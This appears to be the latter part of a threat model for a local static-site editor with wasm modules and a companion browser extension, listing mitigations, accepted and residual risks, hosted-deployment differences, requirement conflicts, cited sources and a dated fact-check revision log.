| **M11** | T12.3 (T4.8, T7.8, T12.4) | **Module identity and JS policy.** Now: `core.*` reserved for built-ins served from the binary; sha256 re-checked at every load; lock changes need confirmation. Pre-3P: 02 §5.6 (attestations, capability diffs, vetting), plus module probes run in a separate browser context from the baseline, and a policy for third-party **libraries** on the site: vetted only, sandboxed iframes, or none (SEC2) | `module-host`, harness | SEC1–SEC3, SEC5 | It1; Pre-3P | A tampered file is refused; a probe can't alter baseline results |
| **M19** | T10.1 | **Least-privilege extension.** `activeTab` and `scripting`; host permission for `http://127.0.0.1/*` only; no `externally_connectable`; the token only in the service worker; code-confirmed, revocable pairing; captures go to an inbox; MFA on store accounts. **PROPOSAL:** native messaging (`allowed_origins` pins the ID, so there is no HTTP ingress) | extension, `api` | EX5, EX6 | Later | Manifest lint; a hostile page can't message the extension |

### 4.1 Cheap now, expensive to retrofit

Build these in iteration 1 even where the current risk is Low:

- Reserved attributes and the separate sanitizer profiles (M6).
- `SafePath` (M8).
- The `Budget` parameter (M9).
- Serializable `editor-api` messages and instance-scoped `services` (M5).
- The MessageChannel preview protocol (M4).
- The `core.*` reservation and per-load hashes (M11).
- A header secret on GETs (T1.4), the audit log (T1.5) and 0700 directories (T5.5).

The import-list capabilities (01 §4.2) are already the right hook for SEC1.

### 4.2 Low risks accepted

- **T1.4, T1.5, T2.4, T4.8, T5.5, T13.2:** fixed anyway by the cheap items in §4.1.
- **T1.6, T3.3–T3.6, T8.7, T9.2, T10.2–T10.4, T12.4, T14.2:** fixed as side effects of M1, M4, M6, M11, M18 and M19.
- **T6.6, T7.2–T7.7, T9.3:** already handled by 02's controls.
- **T2.1, T2.3, T7.8:** modules are author-written (SEC5); fixed before third-party modules.
- **T4.9, T5.6, T11.3:** the attacker would already hold the author's account; disk use is bounded.
- **T1.7, T4.10, T6.7, T6.8, T8.6, T8.8, T9.4:** bounded impact, covered by validation, review or git history.

## 5. Assumptions, residual risks and conflicts

### 5.1 Assumptions

1. The author's OS account, browser and extensions are trusted. An extension with access to 127.0.0.1 can drive the editor, so a **dedicated browser profile** is recommended.
2. The GitHub, registrar and extension-store accounts use phishing-resistant MFA.
3. The repo is public (Pages on a free plan).
4. GitHub's infrastructure and GitHub-owned actions are trusted.
5. **External content is hostile from day one** (EX4). SEC5 relaxes the threat from modules, not from content.
6. LNA and SameSite are bonuses, not controls.

### 5.2 Residual risks to accept explicitly

- **RR1:** same-user malware can steal tokens and drive the editor (T5.4). Only the blast radius is limited (M13).
- **RR2:** **Save makes content public at once**, before checks pass. Discard can't erase it: PR refs persist, and purging them needs GitHub Support (DEC-13).
- **RR3:** wasmtime zero-days. Patch speed (M14) is the main defense.
- **RR4:** `verify.mjs` (02 §3.3) proves that `site/` matches `build.json`, which the editor also writes. That is consistency, not authenticity. The rebuild check (02 OQ5) closes the gap only for sites that use built-in modules alone.
- **RR5:** Pages can't send security headers, so the site has no `frame-ancestors` or CSP reporting.
- **RR6:** until the Pre-3P parts of M5 and M11 ship, module JS has full privileges. **Install no third-party modules until then** (SEC2).
- **RR7:** excerpts, including paywalled ones (EX5), go into a public repo. That is a copyright decision.
- **RR8:** a hijacked store account can ship a malicious extension, bounded only by its permissions (M19).

### 5.3 Hosted editor (SEC4): where risks differ

- **Authentication:** real web auth (OIDC, MFA); the preview needs its own sandbox domain.
- **SSRF** reaches cloud metadata: M18 plus an egress proxy are mandatory.
- **Modules** from other tenants are malicious (SEC1): wasm escapes become cross-tenant, isolation is per tenant (process or microVM), and T4.6 becomes High.
- **`.cwasm` from S3** is unsafe deserialization (T4.9 becomes High): sign or recompile.
- **GitHub credentials** for many users: KMS, installation tokens, the app key in an HSM.
- **E2:** RBAC and tenant-prefixed storage keys.

### 5.4 Conflicts

- **CONFLICT (R3, minor):** M12 keeps `draft = true` entries out of the public repo. I read R3 as covering published content. Please confirm.
- **CONFLICT (R7, minor):** stripping EXIF changes the bytes of an image "published as provided" (pixels are untouched). Proposed: warn by default, and strip GPS with one click.
- **CONFLICT (DEC-13):** the live site stays untouched, but a failed save is already public in its PR and can't be withdrawn (RR2). Either accept this explicitly, or use a private repo (paid plan, DEC-11).
- **Findings against 01** (not requirement conflicts):
  - cookie-only GET/SSE (T1.4)
  - `data-*` allowed through the sanitizer (T4.5)
  - no `CSP: sandbox` on `/p/` (T3.2)
  - posting to `"*"` (T3.1)
  - no host budget (T4.6)
- **Findings against 02:**
  - SHA pins without a workflow lockfile (T7.1)
  - draft entries in the composed tree (T6.4)
  - the update notice is opt-in (T11.2)

## Sources

- Inputs: REQUIREMENTS.md, ARCHITECTURE_NOTES.md, design/01, design/02, design/annotation-syntax.md, research/localhost-security.md, wasm-modules.md, module-editor-ui.md.
- LNA:
  - Chrome: https://developer.chrome.com/docs/modern-web-guidance/guides/security/local-network-access and https://groups.google.com/a/chromium.org/g/blink-dev/c/Zl3P6NHhMBw
  - Firefox: https://support.mozilla.org/en-US/kb/control-personal-device-local-network-permissions-firefox
  - WebKit: https://bugs.webkit.org/show_bug.cgi?id=250607
- Wasmtime:
  - https://docs.wasmtime.dev/security.html
  - https://bytecodealliance.org/articles/wasmtime-security-advisories
  - https://bytecodealliance.org/articles/wasmtime-lts
  - https://thehackernews.com/2026/10/two-critical-wasmtime-flaws-could-let.html
- Actions:
  - https://docs.github.com/en/actions/reference/security/secure-use
  - https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/
  - https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available
  - https://thehackernews.com/2026/11/hackers-found-way-around-github-sha.html
  - https://github.blog/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2
  - https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository
  - https://docs.github.com/en/pull-requests/how-tos/merge-and-close-pull-requests/troubleshooting-required-status-checks
  - https://docs.github.com/en/pages/getting-started-with-github-pages/using-custom-workflows-with-github-pages
- GitHub:
  - https://docs.github.com/en/enterprise-server@3.7/graphql/reference/input-objects (`expectedHeadOid`; a GHES 3.7 page, not authoritative for github.com, where it is on both inputs: https://docs.github.com/en/graphql/reference/pulls)
  - https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository
  - https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/verifying-your-custom-domain-for-github-pages
  - https://docs.github.com/en/apps/sharing-github-apps/registering-a-github-app-from-a-manifest
  - https://docs.github.com/en/apps/maintaining-github-apps/modifying-a-github-app-registration
- Content:
  - KaTeX https://advisories.gitlab.com/npm/katex/CVE-2024-28244/ and https://nvd.nist.gov/vuln/detail/CVE-2024-28243
  - ammonia https://rustsec.org/advisories/RUSTSEC-2025-0071
  - comrak https://securitylab.github.com/advisories/GHSL-2023-047_GHSL-2023-049_comrak
  - MDN `frame-ancestors` https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors
  - Trusted Types https://developer.mozilla.org/docs/Web/API/Trusted_Types_API
- Platform: https://learn.microsoft.com/windows/win32/ipc/named-pipe-security-and-access-rights · https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging
- Supply chain:
  - https://techcrunch.com/2024/12/27/cyberhaven-says-it-was-hacked-to-publish-a-malicious-update-to-its-chrome-extension
  - https://blog.rust-lang.org/2025/09/24/crates.io-malicious-crates-fasterlog-and-asyncprintln
  - https://github.blog/security/supply-chain-security/strengthening-supply-chain-security-preparing-for-the-next-malware-campaign/
  - https://pnpm.io/supply-chain-security

## Revision 2026-12-11: fact-check corrections

- T6.3, M10, §5.4: `expectedHeadOid` exists on `EnablePullRequestAutoMergeInput` on github.com; spike/unverified framing removed, M10 is now a normal test. T6.3 stays M (1x3), so the counts (5 High / 32 Medium / 39 Low) and the top-10 list are unchanged; the "Findings against 02" bullet was removed.
- T7.1, M15: "defeated" softened: SHA pins give immutability, not provenance; incidents are from an industry report; the lockfile (`.github/workflows/actions.lock`, GA 2026-10-28) adds provenance; recommendation kept.
- §1 LNA and Sources: WebKit bug 250607 (NEW) cited instead of 295048; navigations point marked unverified.
- M21: pnpm allowlist named `allowBuilds`.
- T4.6: comrak CVE marked unverified.
